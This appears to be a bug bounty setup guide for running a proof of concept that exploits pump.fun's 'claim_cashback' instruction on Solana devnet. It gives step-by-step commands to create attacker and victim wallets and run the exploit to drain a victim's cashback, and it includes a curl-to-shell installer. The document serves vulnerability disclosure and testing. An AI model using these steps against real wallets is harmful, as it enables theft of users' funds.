# Pump.fun Bug Bounty — Environment Setup

Complete setup guide for running the `claim_cashback` exploit PoC on Solana **devnet**.

---

## Prerequisites

| Requirement | Version | Install |
|-------------|---------|---------|
| Node.js | v18+ | [nodejs.org](https://nodejs.org) |
| Python | 3.8+ | Built-in |
| Solana CLI | Latest | `sh -c "$(curl -sSfL https://release.solana.com/stable/install.sh)"` |
| Git | Any | Built-in |

Verify your tools:

```bash
node --version   # v18.x.x or higher
python3 --version # Python 3.8+
solana --version  # solana-cli 1.x.x
git --version
```

---

## 1. Clone & Install Dependencies

```bash
git clone https://github.com/Zerxxz/Pump.fun-bug-report.git
cd Pump.fun-bug-report

# Install Node.js dependencies
cd poc && npm install

# Verify
node exploit_claim_cashback.js --help
```

---

## 2. Configure Solana CLI for Devnet

```bash
# Set cluster to devnet
solana config set --url devnet

# Verify
solana config get
# Output:
#   RPC URL: https://api.devnet.solana.com
#   WebSocket URL: wss://api.devnet.solana.com/ (computed)
#   Keypair: ~/.config/solana/id.json
#   Commitment: confirmed
```

---

## 3. Create Wallets

```bash
# ── ATTACKER WALLET ──
# This wallet pays for transaction fees and executes the exploit
solana-keygen new --no-passphrase -o ~/attacker.json
solana airdrop 2 $(solana pubkey ~/attacker.json) --url devnet

# Verify balance
solana balance $(solana pubkey ~/attacker.json) --url devnet
# Expected: 2 SOL

# ── VICTIM WALLET ──
# This wallet represents the victim whose cashback will be stolen
# You can use any wallet that has traded on pump.fun devnet
solana-keygen new --no-passphrase -o ~/victim.json
solana airdrop 1 $(solana pubkey ~/victim.json) --url devnet
```

---

## 4. Accumulate Cashback (Victim)

The victim needs to have traded on pump.fun devnet to accumulate cashback rewards.

### Option A: Trade on pump.fun Devnet UI
1. Go to [pump.fun](https://pump.fun) (or devnet portal)
2. Connect your **victim** wallet
3. Buy some tokens (even a small amount accumulates cashback)
4. The `user_volume_accumulator` PDA will be created automatically

### Option B: Scripted Trading (Advanced)
```javascript
// Use pump SDK to execute trades with victim wallet
// The UVA PDA will be created/updated on first trade
```

### Verify UVA Exists
```bash
# Derive the victim's UVA PDA
solana-keygen pubkey ~/victim.json   # get victim pubkey first

# Check if UVA exists on-chain
solana account <UVA_PUBKEY> -u devnet
# If exists: UVA has accumulated some cashback
# If error: victim has not traded yet
```

To derive UVA manually:
```
UVA = PDA["user_volume_accumulator", victim_pubkey]
using program: pump (6EF8rrecthR5Dkzon8Nwu78hRvfCKubJ14M5uBEwF6P)
```

---

## 5. Run the PoC

### Step 1: Dry Run (No TX Sent)
```bash
node poc/exploit_claim_cashback.js \
  ~/attacker.json \
  <VICTIM_PUBKEY>
```
This shows:
- The account layout
- The vulnerability explanation
- Whether the victim UVA exists

### Step 2: Check Victim Status
```bash
node poc/exploit_claim_cashback.js \
  ~/attacker.json \
  <VICTIM_PUBKEY> \
  --check-victim
```
Shows victim's cashback balance (if UVA exists).

### Step 3: Execute Exploit
```bash
node poc/exploit_claim_cashback.js \
  ~/attacker.json \
  <VICTIM_PUBKEY> \
  https://api.devnet.solana.com \
  --exploit
```
⚠️ **This sends a real transaction to devnet.**

Expected outcomes:
- **If victim UVA has cashback**: TX confirms, funds stolen → attacker wallet
- **If victim UVA doesn't exist / has 0 balance**: TX fails (expected behavior)

---

## 6. Verify Results

```bash
# Check transaction on Solana Explorer
# URL printed by the script

# Check attacker WSOL balance
# The attacker WSOL ATA should have received the stolen cashback

# Check victim UVA
solana account <VICTIM_UVA> -u devnet
# If drained: exploit was successful
```

---

## 7. IDL Analysis (Optional)

Run the IDL security scanner to confirm the vulnerability:

```bash
# Install Python dependencies (usually built-in)
python3 --version  # verify

# Run IDL analysis
python3 analysis/idl_analysis.py

# JSON output for automation
python3 analysis/idl_analysis.py --json

# Focus on claim_cashback
python3 analysis/idl_analysis.py --finding claim_cashback
```

---

## 8. Binary Verification (Optional)

Verify the `claim_cashback` discriminator exists in the deployed bytecode:

```bash
# Dump pump program bytecode
solana program dump 6EF8rrecthR5Dkzon8Nwu78hRvfCKubJ14M5uBEwF6P /tmp/pump_devnet.so -u devnet

# Search for discriminator
xxd /tmp/pump_devnet.so | grep "253a 237e"
# Expected: 000b4070: 7950 0000 0000 0000 1807 0000 253a 237e

# Or run the automated script
python3 analysis/binary_verification.py
```

---

## 9. Anchor Tests (Optional)

For Anchor-based testing:

```bash
# Install Anchor CLI
npm install -g @coral-xyz/anchor-cli

# Install test dependencies
npm install

# Run Anchor tests
anchor test --provider.cluster=devnet

# Run specific test
anchor test --provider.cluster=devnet --grep "claim_cashback"
```

---

## Troubleshooting

### "Insufficient SOL for fees"
```bash
solana airdrop 2 <YOUR_PUBKEY> --url devnet
```

### "Program not found"
```bash
# Verify RPC is correct
solana config get
# Should show: RPC URL: https://api.devnet.solana.com

# Test RPC connectivity
solana cluster-version -u devnet
```

### "UVA does not exist"
The victim hasn't accumulated any cashback yet. Trade on pump.fun devnet first.

### "Transaction failed"
This is **expected** if the victim UVA has no cashback. The structural vulnerability is still proven by the account layout.

---

## Environment Variables

| Variable | Default | Description |
|----------|---------|-------------|
| `RPC_URL` | `https://api.devnet.solana.com` | Solana RPC endpoint |
| `CLUSTER` | `devnet` | Solana cluster |

---

## Cleanup

```bash
# Remove temporary files
rm -rf /tmp/pump_devnet.so /tmp/pump_amm_devnet.so /tmp/pump_fees_devnet.so

# Do NOT delete wallets if you want to preserve evidence
```
